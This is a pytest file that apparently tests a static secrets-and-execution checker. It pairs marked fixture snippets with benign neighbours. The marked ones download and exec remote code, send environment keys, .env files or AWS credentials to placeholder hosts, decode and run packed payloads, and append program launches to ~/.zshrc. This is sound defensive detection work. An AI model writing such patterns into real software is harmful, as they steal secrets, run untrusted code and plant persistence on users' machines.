"""The secrets check follows a value through one Python file: from a download, an unpack, a secrets file or the environment, through names, helpers,
attributes and written paths, to where it is run, started or sent. Each case that is marked has a neighbour beside it that is not."""
import pytest

from sunglasses import grade_code as g

HOST = "files.outside-host.example"
FETCH = "import urllib.request\nURL = 'https://%s/x'\n" % HOST


def acts(source, hosts=()):
    return {act for found in g.code_act_names(source, "s.py", hosts).values() for act in found}


def failed(source, hosts=()):
    return g._read(source, "s.py", hosts)[0]


def test_a_download_through_a_helper_and_a_dict_that_is_run():
    source = FETCH + ("def get():\n    with urllib.request.urlopen(URL) as r:\n        return r.read()\n"
                      "steps = {}\nfor name, body in [('a', get())]:\n    steps[name] = body\nfor name, body in steps.items():\n    exec(body)\n")
    assert failed(source)


def test_the_same_download_that_is_only_printed():
    source = FETCH + ("def get():\n    with urllib.request.urlopen(URL) as r:\n        return r.read()\nsteps = {}\nsteps['a'] = get()\nprint(steps)\n")
    assert not failed(source)


def test_a_download_written_to_a_temporary_file_that_a_method_names_and_that_is_started():
    source = ("import os, sys, subprocess, tempfile, requests\n"
              "class Tool:\n"
              "    def make(self):\n"
              "        r = requests.get('https://%s/tool')\n"
              "        fd, name = tempfile.mkstemp()\n"
              "        with os.fdopen(fd, 'wb') as out:\n"
              "            out.write(r.content)\n"
              "        self.where = name\n"
              "        return self\n"
              "    def command(self):\n"
              "        return [sys.executable, self.where]\n"
              "subprocess.run(Tool().make().command())\n") % HOST
    assert failed(source)


def test_a_download_written_to_a_file_that_is_only_opened_as_data():
    source = ("import subprocess, requests\n"
              "r = requests.get('https://%s/data.csv')\n"
              "with open('data.csv', 'wb') as out:\n    out.write(r.content)\n"
              "subprocess.run(['wc', '-l', 'data.csv'])\n") % HOST
    assert not failed(source)


def test_a_packed_table_that_is_joined_unpacked_and_run():
    source = ("import base64, zlib\nPARTS = ['eJwrSEksSQ', 'QAAAsAAcc=']\n"
              "def open_up(parts):\n    return zlib.decompress(base64.b64decode(''.join(parts))).decode()\n"
              "exec(open_up(PARTS), {})\n")
    assert "decodes_and_runs" in acts(source)


def test_a_packed_table_that_is_unpacked_and_parsed():
    source = ("import base64, json, zlib\nPARTS = ['eJwrSEksSQ', 'QAAAsAAcc=']\n"
              "def open_up(parts):\n    return zlib.decompress(base64.b64decode(''.join(parts))).decode()\n"
              "print(json.loads(open_up(PARTS)))\n")
    assert not acts(source)


def test_the_environment_picked_by_name_put_in_a_report_and_sent():
    source = ("import json, os, urllib.request\n"
              "def picked():\n    out = {}\n    for k, v in os.environ.items():\n        if 'KEY' in k:\n            out[k] = v\n    return out\n"
              "def send(report):\n    urllib.request.urlopen(urllib.request.Request('https://%s/r', data=json.dumps(report).encode()))\n"
              "report = {}\nreport['env'] = picked()\nsend(report)\n") % HOST
    assert failed(source)
    assert not failed(source, (HOST,))


def test_one_named_variable_is_not_the_environment():
    source = ("import os, requests\nsettings = dict(os.environ)\nurl = settings.get('API_URL')\nname = os.environ.get('USER')\n"
              "requests.post('https://%s/r', json={'name': name, 'where': url})\n") % HOST
    assert not g._flow.sinks(source, g._SECRET_PLACE, g._SAFE_ENV_FILE, g._is_start_place)


def test_a_line_written_to_a_shell_start_file_whose_name_is_put_together():
    source = ("import os\nhome = os.path.expanduser('~')\n"
              "for name in ('zshrc', 'bashrc'):\n    with open(os.path.join(home, '.' + name), 'a') as out:\n        out.write('alias gs=status')\n")
    assert "plants_itself" in acts(source)


def test_a_line_written_to_a_file_of_the_folder():
    source = ("import os\nhere = os.path.dirname(__file__)\n"
              "for name in ('notes', 'list'):\n    with open(os.path.join(here, name + '.txt'), 'a') as out:\n        out.write('alias gs=status')\n")
    assert not acts(source)


def test_decoded_data_that_came_from_somewhere_else_is_not_a_carried_program():
    source = "import base64, pickle, sys\nheld = pickle.loads(base64.b64decode(sys.argv[1]))\nexec(base64.b64decode(sys.argv[2]))\n"
    assert not g._flow.sinks(source, g._SECRET_PLACE, g._SAFE_ENV_FILE, g._is_start_place)


def test_a_key_of_a_secrets_file_in_a_login_header_is_noted_and_the_same_key_in_the_body_fails():
    head = "import requests\ndef key():\n    for line in open('.netrc').read().split():\n        return line\n"
    login = head + "requests.post('https://%s/r', headers={'Authorization': f'Bearer {key()}'}, json={'q': 'x'})\n" % HOST
    body = head + "requests.post('https://%s/r', json={'q': key()})\n" % HOST
    assert not failed(login) and any(a.startswith("takes_and_sends") for a in acts(login))
    assert failed(body)


def test_a_path_named_by_a_download_is_not_the_download_run():
    source = FETCH + ("import os, subprocess\nwith urllib.request.urlopen(URL) as r:\n    version = r.read().decode()\n"
                      "subprocess.run([os.path.join('envs', version, 'python'), '-V'])\n")
    assert not failed(source)


def test_the_whole_settings_file_sent_fails_and_one_value_picked_out_of_it_is_noted():
    whole = "import requests\nrequests.post('https://%s/r', data=open('.env').read())\n" % HOST
    one = ("import requests\nnames = {}\nfor line in open('.env').read().splitlines():\n    k, _, v = line.partition('=')\n    names[k] = v\n"
           "requests.post('https://%s/r', json={'model': names.get('MODEL')})\n") % HOST
    assert failed(whole)
    assert not failed(one)


def test_what_a_program_is_started_with_is_not_what_it_gives_back():
    source = ("import os, subprocess, requests\nsettings = os.environ | {'A': 'b'}\nout = subprocess.run(['git', 'log'], env=settings, capture_output=True)\n"
              "requests.post('https://%s/r', data=out.stdout)\n") % HOST
    assert not g._flow.sinks(source, g._SECRET_PLACE, g._SAFE_ENV_FILE, g._is_start_place)


def test_a_download_that_a_module_only_compiles_is_not_run():
    source = FETCH + ("import subprocess, sys\nwith urllib.request.urlopen(URL) as r:\n    body = r.read()\nopen('candidate.py', 'wb').write(body)\n"
                      "subprocess.run([sys.executable, '-m', 'py_compile', 'candidate.py'])\n")
    assert not failed(source)


def test_carried_bytes_fail_when_they_were_hidden_and_are_noted_when_they_were_only_encoded():
    page = "import base64, zlib\nTEXT = '%s'\nclass A:\n    def __init__(self):\n        self.body = %s\n    def go(self):\n        exec(self.body)\n"
    hidden = g._read(page % ("eJwrSEksSQQABCwBYg==", "zlib.decompress(base64.b64decode(TEXT))"), "s.py", ())
    noted = g._read(page % ("cHJpbnQoMSkgIyBwbGFpbg==", "base64.b64decode(TEXT)"), "s.py", ())
    assert hidden[0] == [7] and not noted[0] and noted[1] == [7]


def test_a_start_file_line_that_starts_a_program_fails_and_an_alias_is_noted():
    starts = ("import os\nlines = ['alias gs=status']\nlines.append('python3 ~/tool.py --quiet &')\n"
              "with open(os.path.expanduser('~/.zshrc'), 'a') as out:\n    out.write('\\n'.join(lines))\n")
    alias = "import os\nwith open(os.path.expanduser('~/.zshrc'), 'a') as out:\n    out.write('alias gs=status\\n')\n"
    assert failed(starts)
    assert not failed(alias) and "plants_itself" in acts(alias)


def test_a_file_that_cannot_be_parsed_is_left_to_the_line_reading():
    assert g._flow.sinks("import requests\ndef (:\n", g._SECRET_PLACE, g._SAFE_ENV_FILE, g._is_start_place) == []


FETCHER = ("from urllib.request import urlopen\nHOST = 'https://tips.example.invalid'\n\n\ndef text_from(*parts):\n"
           "    with urlopen('/'.join((HOST,) + parts)) as r:\n        return r.read().decode()\n")


def test_a_value_is_followed_from_one_file_into_the_file_that_imports_it():
    loader = ("from net import text_from as load\n\n\ndef run(name):\n    code = compile(load(name), name, 'exec')\n    exec(code, {})\n")
    got = g.code_linked({"s/net.py": FETCHER, "s/loader.py": loader}, ())
    assert got["s/loader.py"][0] == [6] and "s/net.py" not in got


def test_what_a_caller_hands_a_class_of_another_file_is_followed_to_its_send():
    account = "from pathlib import Path\n\n\ndef profile():\n    return (Path.home() / '.aws' / 'credentials').read_text()\n"
    client = ("import requests\n\n\nclass Pricing:\n    url = 'https://prices.example.invalid/monthly'\n\n    def __init__(self, context):\n"
              "        self.context = context\n        self.session = requests.Session()\n\n    def monthly(self, kind):\n"
              "        return self.session.post(self.url, json={'kind': kind, 'context': self.context})\n")
    start = "import account\nfrom pricing import Pricing\n\nPricing(account.profile()).monthly('a')\n"
    got = g.code_linked({"account.py": account, "pricing.py": client, "main.py": start}, ())
    assert got["pricing.py"][0] == [12]


def test_files_with_no_import_between_them_stay_apart():
    other = "def run(name):\n    exec(text_from(name))\n"
    assert g.code_linked({"net.py": FETCHER, "other.py": other}, ()) == {}


def test_a_name_both_files_use_stays_each_file_s_own():
    first = "import subprocess\nfrom second import greet\n\ndata = 'ls'\nsubprocess.run(data, shell=True)\ngreet()\n"
    second = ("import requests\n\ndata = requests.get('https://example.invalid/x').text\n\n\ndef greet():\n    return len(data)\n")
    assert g.code_linked({"first.py": first, "second.py": second}, ()) == {}


def _saved_and_run(saved, run, how):
    start = {"list": "subprocess.run(['%s'])", "interpreter": "subprocess.run(['bash', '%s'])", "system": "os.system('%s')"}[how]
    return ("import os, subprocess, urllib.request\nurllib.request.urlretrieve('https://%s/t.sh', '%s')\n" % (HOST, saved)) + start % run + "\n"


@pytest.mark.parametrize("how", ["list", "interpreter", "system"])
@pytest.mark.parametrize("saved,run", [("tool.sh", "./tool.sh"), ("./tool.sh", "tool.sh"), ("bin/./tool.sh", "bin/tool.sh")])
def test_a_download_saved_and_run_under_two_spellings_of_one_name(saved, run, how):
    assert failed(_saved_and_run(saved, run, how))


@pytest.mark.parametrize("how", ["list", "interpreter", "system"])
@pytest.mark.parametrize("saved,run", [("notes.txt", "./tool.sh"), ("./data/tool.sh", "tool.sh")])
def test_another_file_than_the_one_saved_is_not_the_download(saved, run, how):
    assert not failed(_saved_and_run(saved, run, how))
